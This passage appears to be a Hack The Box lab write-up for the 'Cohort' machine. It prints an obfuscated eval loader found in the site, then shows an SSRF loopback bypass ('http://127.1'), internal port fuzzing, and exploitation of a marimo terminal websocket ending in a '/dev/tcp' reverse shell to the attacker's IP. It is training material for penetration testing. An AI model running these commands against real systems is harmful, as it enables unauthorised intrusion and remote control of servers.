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";

  function _0x39b581(_0x3275b6) {

    var _0x5cc182 = atob(_0x3275b6);

    var _0x403646 = new Uint8Array(_0x5cc182.length);

    for (var _0x21e008 = 0; _0x21e008 < _0x5cc182.length; _0x21e008++) {

      _0x403646[_0x21e008] = _0x5cc182.charCodeAt(_0x21e008);

    }

    return _0x403646;

  }

  function _0x7654c7() {

    if (!window.crypto || !window.crypto.subtle) {

      return;

    }

    window.crypto.subtle.importKey("raw", _0x39b581(_0x16829b), {

      name: "AES-GCM"

    }, false, ["decrypt"]).then(function (_0x922cef) {

      return window.crypto.subtle.decrypt({

        name: "AES-GCM",

        iv: _0x39b581(_0xd4dcec)

      }, _0x922cef, _0x39b581(_0x5189ce));

    }).then(function (_0xbd5aa6) {

      (0, eval)(new TextDecoder().decode(_0xbd5aa6));

    }).catch(function () {});

  }

  if (document.readyState !== "loading") {

    _0x7654c7();

  } else {

    document.addEventListener("DOMContentLoaded", _0x7654c7);

  }

})();
```

Decrypt the code using provided key, and info for AES-GCM

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-3369b621f86888353f7fb12389a541d3.png)

```html
/* Cohort Analytics - client-side rendered site.
   The page DOM is built here at runtime (the HTML shell ships empty). Content
   render + scroll-reveal + the Client Insights source validator all live here. */
(function () {
  "use strict";

  var HEADER = function (page) {
    var right = page === "portal"
      ? '<a class="btn btn-ghost" href="/">Back to site</a>'
      : '<a class="btn btn-ghost" href="/portal.html">Client Insights</a>';
    return ''
      + '<header><div class="wrap nav">'
      + '<a class="brand" href="/"><span class="mark" aria-hidden="true"></span> Cohort Analytics</a>'
      + '<nav class="nav-links" aria-label="Primary">'
      + '<a href="/#services">Services</a><a href="/#approach">Approach</a>'
      + '<a href="/#results">Results</a><a href="/#team">Team</a></nav>'
      + '<div class="nav-cta">' + right + '</div>'
      + '</div></header>';
  };

  var FOOTER = ''
    + '<footer><div class="wrap"><div class="foot">'
    + '<div><a class="brand" href="/" style="color:var(--ink)"><span class="mark" aria-hidden="true"></span> Cohort Analytics</a>'
    + '<p style="margin-top:14px;max-width:34ch;">Retention intelligence for subscription businesses.</p></div>'
    + '<div class="foot-cols">'
    + '<div class="foot-col"><b>Company</b><a href="/#services">Services</a><a href="/#approach">Approach</a><a href="/#team">Team</a></div>'
    + '<div class="foot-col"><b>Clients</b><a href="/portal.html">Client Insights</a></div>'
    + '</div></div>'
    + '<p style="margin-top:34px;color:var(--ink-faint);font-size:0.84rem;">&copy; Cohort Analytics. Registered in the United Kingdom.</p>'
    + '</div></footer>';

  var HOME = ''
    + '<section class="hero"><div class="wrap hero-grid"><div>'
    + '<h1>Retention is a measurement problem before it is a growth problem.</h1>'
    + '<p class="lede">We help subscription teams read their cohort data honestly, find where accounts quietly slip away, and decide what to fix first.</p>'
    + '<div class="hero-cta"><a class="btn btn-primary" href="/portal.html">Open Client Insights</a>'
    + '<a class="btn btn-ghost" href="/#approach">How we work</a></div></div>'
    + '<div class="hero-figure reveal"><div class="viz">'
    + '<div class="viz-head"><span>Retention by cohort</span><span class="viz-tag">Q2</span></div>'
    + '<div class="viz-bars"><i style="--h:62%"></i><i style="--h:77%"></i><i style="--h:70%"></i><i style="--h:88%"></i><i style="--h:81%"></i><i style="--h:93%"></i></div>'
    + '<div class="viz-axis"><span>Jan</span><span>Feb</span><span>Mar</span><span>Apr</span><span>May</span><span>Jun</span></div>'
    + '</div></div>'
    + '</div></section>'

    + '<section id="services" class="services"><div class="wrap">'
    + '<div class="section-head"><p class="kicker">What we do</p>'
    + '<h2>Four engagements, one question: who stays, and why.</h2></div>'
    + '<div class="svc-grid">'
    + '<div class="svc lead reveal"><div><div class="num">01</div><h3>Cohort and retention modelling</h3>'
    + '<p>We rebuild your retention curves from raw events, separate true churn from billing noise, and show which acquisition cohorts actually hold.</p></div>'
    + '<p style="color:var(--ink-faint);font-size:0.9rem;margin-top:24px;">Most engagements start here, with a two-week read of your existing data.</p></div>'
    + '<div class="svc reveal"><div class="num">02</div><h3>Churn forecasting</h3><p>Survival models that estimate account-level risk on a rolling basis, scored against revenue rather than logins.</p></div>'
    + '<div class="svc reveal"><div class="num">03</div><h3>Activation analytics</h3><p>We trace the first-30-day paths that predict a renewal, then tell you which onboarding steps are worth the effort.</p></div>'
    + '<div class="svc reveal"><div class="num">04</div><h3>Reporting that gets read</h3><p>A small set of dashboards your operators trust, wired to the same definitions finance uses, refreshed on a schedule.</p></div>'
    + '<div class="svc reveal"><div class="num">05</div><h3>Source review</h3><p>Before we model anything, we validate every feed you point us at, so the numbers reconcile from day one.</p></div>'
    + '</div></div></section>'

    + '<section id="approach"><div class="wrap split">'
    + '<div class="split-media reveal viz-curve" role="img" aria-label="Illustrative retention trend"></div>'
    + '<div><h2>We work in the open, on your data, with definitions you can defend.</h2>'
    + '<p class="lede" style="margin-top:16px;">No black boxes. Every model we ship comes with the query that produced it and a plain-language note on what it assumes.</p>'
    + '<div class="steps">'
    + '<div class="step reveal"><b>A</b><p>Connect your warehouse or a read-only export, and agree on what a retained account means.</p></div>'
    + '<div class="step reveal"><b>B</b><p>Reconcile the raw feed against billing so the cohort sizes match the invoices.</p></div>'
    + '<div class="step reveal"><b>C</b><p>Model, review together, and hand back the notebook so your team can keep running it.</p></div>'
    + '</div></div></div></section>'

    + '<section id="results" class="results"><div class="wrap">'
    + '<div class="section-head"><p class="kicker">Outcomes</p><h2>What teams tend to see in the first two quarters.</h2></div>'
    + '<div class="metrics">'
    + '<div class="metric reveal"><div class="figure">20 to 40%</div><div class="label">fewer accounts misclassified as churned once billing is reconciled</div></div>'
    + '<div class="metric reveal"><div class="figure">3 weeks</div><div class="label">from kickoff to a retention model the operating team trusts</div></div>'
    + '<div class="metric reveal"><div class="figure">1 source</div><div class="label">of truth for cohort definitions, shared by product and finance</div></div>'
    + '</div>'
    + '<p class="note">Figures are representative ranges from recent engagements, not guarantees. Results depend on data quality and how quickly definitions are agreed.</p>'
    + '</div></section>'

    + '<section id="team"><div class="wrap">'
    + '<div class="section-head"><h2>A small team that does the analysis itself.</h2>'
    + '<p>No layered account management. The people who scope your engagement are the ones in your data.</p></div>'
    + '<div class="people">'
    + '<div class="person reveal"><span class="avatar" aria-hidden="true">MQ</span><div><strong>Mara Quinteros</strong><div class="role">Founder, retention modelling</div></div></div>'
    + '<div class="person reveal"><span class="avatar" aria-hidden="true">DO</span><div><strong>Devin Oyelaran</strong><div class="role">Analytics engineering</div></div></div>'
    + '</div></div></section>'

    + '<section class="cta-band"><div class="wrap inner">'
    + '<h2>Have a feed you want validated?</h2>'
    + '<a class="btn btn-primary" href="/portal.html">Open Client Insights</a>'
    + '</div></section>';

  var PORTAL = ''
    + '<section class="portal"><div class="wrap">'
    + '<div class="section-head" style="margin-bottom:36px;"><span class="tag">Client Insights</span>'
    + '<h2 style="margin-top:14px;">Register a report source URL</h2>'
    + '<p>Point us at a data feed and we fetch it once to confirm it is reachable and returns a format we recognise. Validated sources are queued for reconciliation against your billing export.</p></div>'
    + '<div class="portal-grid"><div class="panel">'
    + '<form id="validate-form" novalidate>'
    + '<div class="field" id="f-url"><label for="url">Source URL</label>'
    + '<input id="url" name="url" type="url" inputmode="url" placeholder="https://reports.example.htb/exports/retention.csv" autocomplete="off" spellcheck="false">'
    + '<span class="help">The endpoint we should fetch. Public report endpoints only.</span>'
    + '<span class="err" id="e-url">Enter a source URL to validate.</span></div>'
    + '<div class="field"><label for="format">Expected format</label>'
    + '<select id="format" name="format"><option value="csv">CSV</option><option value="json">JSON</option><option value="ndjson">NDJSON</option><option value="parquet">Parquet</option></select>'
    + '<span class="help">Used to sanity-check the response before reconciliation.</span></div>'
    + '<button class="btn btn-primary" type="submit" id="submit-btn" style="width:100%;justify-content:center;">Validate source</button>'
    + '</form>'
    + '<div class="result" id="result" aria-live="polite">'
    + '<div class="rhead"><span class="dot" id="r-dot"></span><span id="r-title">Validation result</span></div>'
    + '<div class="skeleton" id="r-skel" hidden><i></i><i></i><i></i></div>'
    + '<pre id="r-body"></pre></div>'
    + '</div>'
    + '<aside class="portal-aside">'
    + '<h3>What validation checks</h3><ul>'
    + '<li>The endpoint resolves and responds within a few seconds.</li>'
    + '<li>The response status and content type look like a real export.</li>'
    + '<li>We capture a short preview so you can confirm it is the right feed.</li></ul>'
    + '<h3 style="margin-top:28px;">Notes</h3><ul>'
    + '<li>For security, internal and loopback addresses are rejected.</li>'
    + '<li>We never store credentials in the URL. Use a signed link or an allow-listed IP instead.</li>'
    + '<li>Validation does not import data. Reconciliation is a separate, scheduled step.</li></ul>'
    + '</aside></div></div></section>';

  function initReveal() {
    var els = document.querySelectorAll(".reveal");
    if (!els.length) return;
    if (!("IntersectionObserver" in window)) {
      els.forEach(function (el) { el.classList.add("in"); });
      return;
    }
    var io = new IntersectionObserver(function (entries) {
      entries.forEach(function (e) {
        if (e.isIntersecting) { e.target.classList.add("in"); io.unobserve(e.target); }
      });
    }, { threshold: 0.18 });
    els.forEach(function (el) { io.observe(el); });
  }

  function initForm() {
    var form = document.getElementById("validate-form");
    if (!form) return;
    var urlField = document.getElementById("f-url");
    var urlInput = document.getElementById("url");
    var btn = document.getElementById("submit-btn");
    var result = document.getElementById("result");
    var rdot = document.getElementById("r-dot");
    var rtitle = document.getElementById("r-title");
    var rskel = document.getElementById("r-skel");
    var rbody = document.getElementById("r-body");

    function setBusy(b) { btn.disabled = b; btn.textContent = b ? "Validating..." : "Validate source"; }
    function show(ok, title, body) {
      rskel.hidden = true;
      rdot.className = "dot" + (ok ? "" : " bad");
      rtitle.textContent = title;
      rbody.textContent = body;
      result.classList.add("show");
    }

    form.addEventListener("submit", function (ev) {
      ev.preventDefault();
      var url = (urlInput.value || "").trim();
      if (!url) { urlField.classList.add("invalid"); urlInput.focus(); return; }
      urlField.classList.remove("invalid");
      result.classList.add("show");
      rbody.textContent = "";
      rtitle.textContent = "Validating source...";
      rdot.className = "dot";
      rskel.hidden = false;
      setBusy(true);

      fetch("/api/validate", {
        method: "POST",
        headers: { "Content-Type": "application/json", "Accept": "application/json" },
        body: JSON.stringify({ url: url, format: document.getElementById("format").value })
      })
        .then(function (r) { return r.json(); })
        .then(function (j) {
          j = j || {};
          if (j.ok) {
            var head = "Reachable. HTTP " + (j.fetched_status != null ? j.fetched_status : "?") +
                       (j.content_type ? " (" + j.content_type + ")" : "");
            show(true, head, (j.preview != null ? j.preview : "") || "(empty response body)");
          } else {
            show(false, "Could not validate source", j.message || "The source could not be validated.");
          }
        })
        .catch(function () { show(false, "Validation service unavailable", "We could not reach the validation service. Please try again shortly."); })
        .finally(function () { setBusy(false); });
    });

    urlInput.addEventListener("input", function () { urlField.classList.remove("invalid"); });
  }

  function render() {
    var root = document.getElementById("app");
    if (!root) return;
    var page = root.getAttribute("data-page") || "home";
    var main = page === "portal" ? PORTAL : HOME;
    root.innerHTML = HEADER(page) + "<main>" + main + "</main>" + FOOTER;
    root.removeAttribute("aria-busy");
    initReveal();
    if (page === "portal") initForm();
    if (window.location.hash) {
      var t = document.querySelector(window.location.hash);
      if (t) t.scrollIntoView();
    }
  }

  if (document.readyState !== "loading") render();
  else document.addEventListener("DOMContentLoaded", render);
})();

```

From this, i identified the attack surface included the route /api/validate, this api receive input in

```url
https://cohort.htb/portal.html
```

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-dbb8b25ba15ec00f0e56e9fae704b4bd.png)

The backend server reject any internal or loopback input.

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-84125b4b0d62f41bddbbb00b2a9c6869.png)

But when i try

```url
http://127.1
```

It bypass the restriction

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-e5a106d0d18aa8fa33e4530b8f6a19bc.png)

Identified SSRF vulnerability. From here, start to enumerate the web content and open port

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-33137e81703e3c48e7d8f0ca824d2ed1.png)

```bash
┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort]
└─$ ffuf -u "https://cohort.htb/api/validate" -X POST -H 'Content-Type: application/json' -d '{"url":"http://127.1:FUZZ"}' -w port.txt -k -fs 86

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : POST
 :: URL              : https://cohort.htb/api/validate
 :: Wordlist         : FUZZ: /home/kali/htbMachine/season-11/Cohort/port.txt
 :: Header           : Content-Type: application/json
 :: Data             : {"url":"http://127.1:FUZZ"}
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response size: 86
________________________________________________

80                      [Status: 200, Size: 1077, Words: 71, Lines: 1, Duration: 350ms]
22                      [Status: 200, Size: 58, Words: 8, Lines: 1, Duration: 1435ms]
443                     [Status: 200, Size: 412, Words: 35, Lines: 1, Duration: 211ms]
5000                    [Status: 200, Size: 192, Words: 20, Lines: 1, Duration: 272ms]
8888                    [Status: 200, Size: 1515, Words: 298, Lines: 1, Duration: 391ms]

```

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-e4b2916f93b1ec87bc6ab669562ac6d5.png)

```bash
┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort]
└─$ ffuf -u "https://cohort.htb/api/validate" -X POST -H 'Content-Type: application/json' -d '{"url":"http://127.1/FUZZ"}' -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt -k -fs 1077

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : POST
 :: URL              : https://cohort.htb/api/validate
 :: Wordlist         : FUZZ: /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt
 :: Header           : Content-Type: application/json
 :: Data             : {"url":"http://127.1/FUZZ"}
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response size: 1077
________________________________________________

Documents and Settings  [Status: 200, Size: 58, Words: 8, Lines: 1, Duration: 241ms]
Program Files           [Status: 200, Size: 58, Words: 8, Lines: 1, Duration: 212ms]
api/experiments         [Status: 200, Size: 192, Words: 20, Lines: 1, Duration: 226ms]
api/experiments/configurations [Status: 200, Size: 192, Words: 20, Lines: 1, Duration: 220ms]
api                     [Status: 200, Size: 192, Words: 20, Lines: 1, Duration: 227ms]
assets                  [Status: 200, Size: 308, Words: 18, Lines: 1, Duration: 352ms]
favicon.ico             [Status: 200, Size: 308, Words: 20, Lines: 1, Duration: 344ms]
reports list            [Status: 200, Size: 58, Words: 8, Lines: 1, Duration: 1461ms]
status                  [Status: 200, Size: 548, Words: 17, Lines: 1, Duration: 1457ms]
:: Progress: [4746/4746] :: Job [1/1] :: 48 req/sec :: Duration: [0:01:20] :: Errors: 0 ::
```

Checking for uri status, founded interesting information.

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-63e0ac38334d529e11c9a6181c38d695.png)

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-5a27cb0c3109ddf4332912de465945ed.png)

```bash
┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort]
└─$ curl "https://cohort.htb/api/validate" -X POST -H 'Content-Type: application/json' -d '{"url":"http://127.1/status"}' -k | jq
  % Total    % Received % Xferd  Average Speed  Time    Time    Time   Current
                                 Dload  Upload  Total   Spent   Left   Speed
100    577 100    548 100     29    365     19   00:01   00:01             26
{
  "ok": true,
  "fetched_status": 200,
  "content_type": "application/json",
  "preview": "{\"service\":\"cohort-edge\",\"status\":\"ok\",\"generated_by\":\"nginx\",\"upstreams\":[{\"name\":\"marketing\",\"host\":\"cohort.htb\",\"root\":\"/var/www/cohort\"},{\"name\":\"insights-api\",\"host\":\"cohort.htb\",\"path\":\"/api/\",\"target\":\"127.0.0.1:5000\"},{\"name\":\"notebooks\",\"host\":\"nb-1be3782a8afd3ad5.cohort.htb\",\"target\":\"127.0.0.1:8888\",\"note\":\"internal analyst workspace, not for external use\"}]}",
  "message": "Source reachable."
}

┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort]
└─$
```

Access to

```url
http://127.1:8888
```

Identified they're running a notebook service on port 8888.

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-b64ca0ef99fd5a11e378a8b21e5c1af7.png)

```bash
┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort]
└─$ curl "https://cohort.htb/api/validate" -X POST -H 'Content-Type: application/json' -d '{"url":"http://127.1:8888"}' -k | jq
  % Total    % Received % Xferd  Average Speed  Time    Time    Time   Current
                                 Dload  Upload  Total   Spent   Left   Speed
100   1542 100   1515 100     27   1010     18   00:01   00:01             22
{
  "ok": true,
  "fetched_status": 200,
  "content_type": "text/html; charset=utf-8",
  "preview": "\n<!DOCTYPE html>\n<html lang=\"en\">\n<head>\n<meta charset=\"UTF-8\">\n<meta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\">\n<title>marimo</title>\n</head>\n<body style=\"\n    background-color: #f4f4f9;\n    display: flex;\n    justify-content: center;\n    align-items: center;\n    height: 100vh;\n    margin: 0;\">\n  <form method=\"POST\" action=\"/auth/login\" style=\"\n    padding: 20px;\n    background-color: white;\n    border-radius: 8px;\n    box-shadow: 0 4px 8px rgba(0,0,0,0.1);\n    width: 300px;\n    text-align: center;\">\n    <div style=\"margin-bottom: 20px;\">\n      <label for=\"password\" style=\"\n        display: block;\n        margin-bottom: 5px;\n        font-size: 16px;\n        font-family: Arial, sans-serif;\n        color: #333;\">Access Token / Password</label>\n      <input id=\"password\" name=\"password\" type=\"password\" style=\"\n        width: 100%;\n        box-sizing: border-box;\n        padding: 8px;\n        border: 1px solid #ccc;\n        border-radius: 4px;\">\n    </div>\n    <button type=\"submit\" style=\"\n        background-color: #1C7362;\n        color: white;\n        padding: 10px 20px;\n        border: none;\n        border-radius: 4px;\n        cursor: pointer;\n        width: 100%;\n        font-size: 16px;\">Login</button>\n    <p style=\"color: red;\"></p>\n  </form>\n</body>\n</html>\n",
  "message": "Source reachable."
}

┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort]
└─$
```

Add the sub domain to /etc/hosts and access to it, identified it using marimo.

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-21885942e28853eb8b2754051fa25a5c.png)

During i am checking for marimo version, i found this, it confirmed the service was vulnerable with CVE-2026-39987

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-6d9414b7304f3d7c0dacf7ddc1915c0f.png)

```bash
┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort]
└─$ curl -s -i "https://nb-1be3782a8afd3ad5.cohort.htb/terminal/ws" \
  -H "Connection: Upgrade" -H "Upgrade: websocket" \
  -H "Sec-WebSocket-Version: 13" \
  -H "Sec-WebSocket-Key: $(openssl rand -base64 16)" -k
HTTP/1.1 101 Switching Protocols
Server: nginx/1.24.0 (Ubuntu)
Date: Sun, 09 Aug 2026 02:30:17 GMT
Connection: upgrade
Upgrade: websocket
Sec-WebSocket-Accept: B72dM0T6u0IRsGdqHRWzGN6vKYE=

ls
^C
```

Using websocat to connected and get reverse shell

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-3719f60d849af181963b138afae710bb.png)

```bash
┌──(nhannha㉿conmeo)-[~/htbMachine/season-11/Cohort]
└─$ websocat -k "wss://nb-1be3782a8afd3ad5.cohort.htb/terminal/ws"
marimo@cohort:~$
id
id

uid=1000(marimo) gid=1000(marimo) groups=1000(marimo)
marimo@cohort:~$
sh -i >& /dev/tcp/10.10.17.79/4444 0>&1
sh -i >& /dev/tcp/10.10.17.79/4444 0>&1
```

![](/assets/img/hack-the-box-machine-season-11-cohort-easy-linux/hack-the-box-machine-season-11-cohort-easy-linux-3e32a5e2bc3edcf39e5e8e230a08f36e.png)

```bash
┌──(nhannha㉿conmeo)-[~]
└─$ nc -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.17.79] from (UNKNOWN) [10.129.20.161] 54826
$ id
uid=1000(marimo) gid=1000(marimo) groups=1000(marimo)
$
```

Gain interactive shell, and get user flag.

